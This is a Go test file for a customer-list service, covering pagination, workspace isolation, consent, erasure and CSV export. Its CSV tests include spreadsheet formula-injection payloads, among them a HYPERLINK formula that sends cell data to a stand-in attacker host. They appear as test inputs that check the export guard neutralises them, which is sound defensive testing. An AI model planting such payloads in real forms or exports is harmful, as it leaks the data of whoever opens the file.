package bio

import (
	"context"
	"errors"
	"fmt"
	"strings"
	"testing"
)

// The customer list.
//
// The three things worth testing hard here:
//
//   * keyset pagination, because offset paging on a list that grows while it is read
//     duplicates and skips rows and nothing reports it;
//   * CSV export, because names arrive from a public form and a spreadsheet will execute
//     one that starts with "=";
//   * erasure, because a plain delete would remove financial records.

func seedCustomer(t *testing.T, h *harness, email string, tags []string, subscribed bool) string {
	t.Helper()
	// tags is NOT NULL with a '{}' default, so a nil slice must become an empty array
	// rather than SQL null. Passing nil here is the natural thing to write in a test and
	// it fails at the constraint, which is the column doing its job.
	if tags == nil {
		tags = []string{}
	}
	var id string
	err := h.pool.QueryRow(context.Background(), `
		INSERT INTO bio_customers (workspace_id, email, name, tags, subscribed, source_type)
		VALUES ($1::uuid, $2, $3, $4, $5, 'email_capture')
		RETURNING id::text`,
		h.ws, strings.ToLower(email), "Name "+email, tags, subscribed).Scan(&id)
	if err != nil {
		t.Fatalf("seed %s: %v", email, err)
	}
	return id
}

func TestPGListCustomersFilters(t *testing.T) {
	h := setup(t)
	ctx := context.Background()

	seedCustomer(t, h, "ada@example.com", []string{"newsletter"}, true)
	seedCustomer(t, h, "bob@example.com", []string{"newsletter", "vip"}, true)
	seedCustomer(t, h, "cleo@other.test", []string{"vip"}, false)

	all, err := ListCustomers(ctx, h.ws, CustomerFilter{})
	if err != nil {
		t.Fatalf("ListCustomers: %v", err)
	}
	if all.Total != 3 || len(all.Customers) != 3 {
		t.Fatalf("got %d of total %d, want 3 and 3", len(all.Customers), all.Total)
	}
	// Tags must never marshal as null: a client mapping over it would crash.
	for _, c := range all.Customers {
		if c.Tags == nil {
			t.Errorf("%s has nil tags rather than an empty slice", c.Email)
		}
	}

	byTag, err := ListCustomers(ctx, h.ws, CustomerFilter{Tag: "vip"})
	if err != nil {
		t.Fatalf("tag filter: %v", err)
	}
	if byTag.Total != 2 {
		t.Errorf("tag=vip total = %d, want 2", byTag.Total)
	}

	bySearch, err := ListCustomers(ctx, h.ws, CustomerFilter{Search: "OTHER.test"})
	if err != nil {
		t.Fatalf("search: %v", err)
	}
	if bySearch.Total != 1 || bySearch.Customers[0].Email != "cleo@other.test" {
		t.Errorf("search matched %d rows, want just cleo", bySearch.Total)
	}

	// Tri-state. An absent filter must show both, or a creator never sees who opted out.
	no := false
	unsub, err := ListCustomers(ctx, h.ws, CustomerFilter{Subscribed: &no})
	if err != nil {
		t.Fatalf("subscribed filter: %v", err)
	}
	if unsub.Total != 1 || unsub.Customers[0].Email != "cleo@other.test" {
		t.Errorf("subscribed=false matched %d rows, want 1", unsub.Total)
	}
	if all.Total != 3 {
		t.Error("the unfiltered list excluded unsubscribed people")
	}
}

// Keyset paging must return every row exactly once, including when rows are inserted
// mid-read. That is the case offset paging gets wrong.
func TestPGListCustomersPaginationIsStableUnderInsertion(t *testing.T) {
	h := setup(t)
	ctx := context.Background()

	for i := 0; i < 12; i++ {
		seedCustomer(t, h, fmt.Sprintf("p%02d@example.com", i), nil, true)
	}

	seen := map[string]int{}
	var cursor string
	for pages := 0; pages < 20; pages++ {
		page, err := ListCustomers(ctx, h.ws, CustomerFilter{Limit: 5, Cursor: cursor})
		if err != nil {
			t.Fatalf("page %d: %v", pages, err)
		}
		for _, c := range page.Customers {
			seen[c.ID]++
		}
		// A new signup arrives between pages. With OFFSET this shifts every later row and
		// the reader both repeats one and misses one.
		seedCustomer(t, h, fmt.Sprintf("late%02d@example.com", pages), nil, true)

		if page.NextCursor == "" {
			break
		}
		cursor = page.NextCursor
	}

	if len(seen) < 12 {
		t.Errorf("saw %d of the original 12 rows; paging skipped some", len(seen))
	}
	for id, n := range seen {
		if n > 1 {
			t.Errorf("row %s was returned %d times; paging is not stable", id, n)
		}
	}
}

// A malformed cursor is an error, not a silent full-list read.
func TestPGListCustomersRejectsBadCursor(t *testing.T) {
	h := setup(t)
	for _, bad := range []string{"!!!", "Zm9v", "MTIzfA"} {
		if _, err := ListCustomers(context.Background(), h.ws, CustomerFilter{Cursor: bad}); err == nil {
			t.Errorf("cursor %q was accepted", bad)
		}
	}
}

func TestPGCustomersAreWorkspaceScoped(t *testing.T) {
	h := setup(t)
	ctx := context.Background()
	id := seedCustomer(t, h, "mine@example.com", []string{"vip"}, true)

	// Control.
	if _, err := GetCustomer(ctx, h.ws, id); err != nil {
		t.Fatalf("CONTROL FAILED: the owner cannot read their own customer: %v", err)
	}

	if _, err := GetCustomer(ctx, h.other, id); !errors.Is(err, ErrNotFound) {
		t.Errorf("another workspace read the customer (%v)", err)
	}
	if err := UpdateCustomerTags(ctx, h.other, id, []string{"hacked"}); !errors.Is(err, ErrNotFound) {
		t.Errorf("another workspace tagged the customer (%v)", err)
	}
	if err := DeleteCustomer(ctx, h.other, id); !errors.Is(err, ErrNotFound) {
		t.Errorf("another workspace deleted the customer (%v)", err)
	}
	page, _ := ListCustomers(ctx, h.other, CustomerFilter{})
	if page.Total != 0 {
		t.Errorf("another workspace listed %d customers", page.Total)
	}

	// And the row survived all of that.
	if _, err := GetCustomer(ctx, h.ws, id); err != nil {
		t.Errorf("the customer was altered by another workspace: %v", err)
	}
}

// Manual tagging replaces, unlike capture which unions. A creator removing a tag expects it
// gone.
func TestPGUpdateCustomerTagsReplacesAndCleans(t *testing.T) {
	h := setup(t)
	ctx := context.Background()
	id := seedCustomer(t, h, "tags@example.com", []string{"old"}, true)

	long := strings.Repeat("x", 60)
	many := make([]string, 0, MaxTagsPerCustomer+10)
	for i := 0; i < MaxTagsPerCustomer+10; i++ {
		many = append(many, fmt.Sprintf("t%02d", i))
	}

	if err := UpdateCustomerTags(ctx, h.ws, id, []string{" keep ", "keep", "", long, "second"}); err != nil {
		t.Fatalf("UpdateCustomerTags: %v", err)
	}
	c, _ := GetCustomer(ctx, h.ws, id)
	// "old" is gone (replaced), duplicates collapsed, blank dropped, over-long dropped.
	if len(c.Tags) != 2 || c.Tags[0] != "keep" || c.Tags[1] != "second" {
		t.Errorf("tags = %v, want exactly [keep second]", c.Tags)
	}

	if err := UpdateCustomerTags(ctx, h.ws, id, many); err != nil {
		t.Fatalf("many tags: %v", err)
	}
	c, _ = GetCustomer(ctx, h.ws, id)
	if len(c.Tags) != MaxTagsPerCustomer {
		t.Errorf("stored %d tags, want the cap of %d", len(c.Tags), MaxTagsPerCustomer)
	}
}

// A dashboard may unsubscribe somebody on request. It may not subscribe them: consent is
// the address owner's to give, and a switch that grants it on their behalf is the one that
// gets a sending domain blocked.
func TestPGDashboardCannotSubscribeOnSomeonesBehalf(t *testing.T) {
	h := setup(t)
	ctx := context.Background()
	id := seedCustomer(t, h, "consent@example.com", nil, false)

	if err := SetSubscribed(ctx, h.ws, id, true); err == nil {
		t.Fatal("the dashboard re-subscribed somebody who had opted out")
	}
	if err := SetSubscribed(ctx, h.ws, id, false); err != nil {
		t.Fatalf("unsubscribing was refused: %v", err)
	}
	c, _ := GetCustomer(ctx, h.ws, id)
	if c.Subscribed {
		t.Error("the customer is still subscribed")
	}
	if c.UnsubscribedAt == nil {
		t.Error("unsubscribed_at was not recorded")
	}
}

// Erasure. The person goes; the sale stays, anonymised.
func TestPGDeleteCustomerAnonymisesOrdersRatherThanDeletingThem(t *testing.T) {
	h := setup(t)
	ctx := context.Background()
	_, productID := seedProduct(t, h, 2500, "usd")

	res, err := RecordOrder(ctx, paidOrder(productID, "txn_erase", 2500, "usd"))
	if err != nil {
		t.Fatalf("RecordOrder: %v", err)
	}
	if res.CustomerID == "" {
		t.Fatal("CONTROL FAILED: the order created no customer, so erasure proves nothing")
	}

	if err := DeleteCustomer(ctx, h.ws, res.CustomerID); err != nil {
		t.Fatalf("DeleteCustomer: %v", err)
	}

	// The person is gone.
	if _, err := GetCustomer(ctx, h.ws, res.CustomerID); !errors.Is(err, ErrNotFound) {
		t.Errorf("the customer row survived erasure (%v)", err)
	}

	// The sale is not. Deleting it would both falsify revenue the creator has already
	// reconciled and destroy a record that has to be retained for tax.
	var orders int
	var email string
	var name *string
	var custID *string
	var amount int
	if err := h.pool.QueryRow(ctx, `
		SELECT COUNT(*) OVER (), customer_email, customer_name, customer_id::text, amount_minor
		  FROM bio_orders WHERE provider_transaction_id = 'txn_erase'
	`).Scan(&orders, &email, &name, &custID, &amount); err != nil {
		t.Fatalf("read order: %v", err)
	}
	if orders != 1 {
		t.Fatalf("%d orders remain, want the sale retained", orders)
	}
	if amount != 2500 {
		t.Errorf("amount = %d after erasure, want 2500 unchanged", amount)
	}
	// And it identifies nobody.
	if strings.Contains(email, "example.com") || name != nil || custID != nil {
		t.Errorf("the order still carries personal data: email=%q name=%v customer_id=%v",
			email, name, custID)
	}
}

// CSV export

// The injection guard. Names come from a public form, so an attacker chooses them. Excel,
// Sheets and LibreOffice evaluate a cell beginning with =, +, - or @ as a formula, so a
// hostile "name" runs when the creator opens an export they trust because they made it.
func TestCSVSafeNeutralisesFormulaInjection(t *testing.T) {
	dangerous := []string{
		`=HYPERLINK("//attacker.test?"&A1,"click")`,
		`+1+1`,
		`-2+3`,
		`@SUM(A1:A9)`,
		"\tstartswithtab",
		"\rstartswithcr",
	}
	for _, in := range dangerous {
		got := csvSafe(in)
		if !strings.HasPrefix(got, "'") {
			t.Errorf("csvSafe(%q) = %q; a spreadsheet will execute this", in, got)
		}
	}

	// Ordinary values must pass through untouched. Over-quoting every cell would make
	// every export ugly for no benefit.
	for _, in := range []string{"", "ada@example.com", "Ada Lovelace", "a=b", "no-leading", "1+1"} {
		if got := csvSafe(in); got != in {
			t.Errorf("csvSafe(%q) = %q, want it unchanged", in, got)
		}
	}
}

func TestPGExportCustomersCSV(t *testing.T) {
	h := setup(t)
	ctx := context.Background()

	seedCustomer(t, h, "plain@example.com", []string{"newsletter"}, true)
	// A hostile display name, exactly as a public form would let somebody submit one.
	var hostileID string
	err := h.pool.QueryRow(ctx, `
		INSERT INTO bio_customers (workspace_id, email, name, subscribed, source_type)
		VALUES ($1::uuid, 'evil@example.com', $2, TRUE, 'email_capture')
		RETURNING id::text`,
		h.ws, `=HYPERLINK("//attacker.test","free money")`).Scan(&hostileID)
	if err != nil {
		t.Fatalf("seed hostile: %v", err)
	}

	var records [][]string
	if err := ExportCustomersCSV(ctx, h.ws, CustomerFilter{}, func(rec []string) error {
		records = append(records, append([]string{}, rec...))
		return nil
	}); err != nil {
		t.Fatalf("ExportCustomersCSV: %v", err)
	}

	if len(records) != 3 {
		t.Fatalf("got %d records, want a header plus two rows", len(records))
	}
	if records[0][0] != "email" {
		t.Errorf("first record is not the header: %v", records[0])
	}

	found := false
	for _, rec := range records[1:] {
		for _, cell := range rec {
			if strings.HasPrefix(cell, "=") {
				t.Errorf("an exported cell begins with '=' and will be executed: %q", cell)
			}
			if strings.HasPrefix(cell, "'=HYPERLINK") {
				found = true
			}
		}
	}
	if !found {
		t.Error("the hostile name is missing from the export; it must be included but neutralised")
	}
}

// A filtered export must export the filter, not everything. Exporting the wrong set is a
// privacy problem, not just a bug.
func TestPGExportRespectsTheFilter(t *testing.T) {
	h := setup(t)
	ctx := context.Background()
	seedCustomer(t, h, "in@example.com", []string{"vip"}, true)
	seedCustomer(t, h, "out@example.com", []string{"other"}, true)

	var rows int
	body := strings.Builder{}
	if err := ExportCustomersCSV(ctx, h.ws, CustomerFilter{Tag: "vip"}, func(rec []string) error {
		rows++
		body.WriteString(strings.Join(rec, ","))
		return nil
	}); err != nil {
		t.Fatalf("export: %v", err)
	}
	if rows != 2 {
		t.Errorf("exported %d records, want a header plus the one matching row", rows)
	}
	if strings.Contains(body.String(), "out@example.com") {
		t.Error("the export included a customer outside the filter")
	}
}

// A write failure must abort rather than be swallowed, or a client disconnecting halfway
// leaves a truncated file that looks complete.
func TestExportPropagatesWriteFailure(t *testing.T) {
	h := setup(t)
	ctx := context.Background()
	seedCustomer(t, h, "x@example.com", nil, true)

	want := errors.New("client gone")
	err := ExportCustomersCSV(ctx, h.ws, CustomerFilter{}, func([]string) error { return want })
	if !errors.Is(err, want) {
		t.Errorf("export returned %v, want the write error propagated", err)
	}
}

func TestPGWorkspaceTags(t *testing.T) {
	h := setup(t)
	ctx := context.Background()
	seedCustomer(t, h, "a@example.com", []string{"zeta", "alpha"}, true)
	seedCustomer(t, h, "b@example.com", []string{"alpha"}, true)

	tags, err := WorkspaceTags(ctx, h.ws)
	if err != nil {
		t.Fatalf("WorkspaceTags: %v", err)
	}
	// Distinct and sorted, so the filter menu is stable between loads.
	if len(tags) != 2 || tags[0] != "alpha" || tags[1] != "zeta" {
		t.Errorf("tags = %v, want [alpha zeta]", tags)
	}

	other, err := WorkspaceTags(ctx, h.other)
	if err != nil {
		t.Fatalf("other workspace: %v", err)
	}
	if len(other) != 0 {
		t.Errorf("another workspace saw tags %v", other)
	}
}
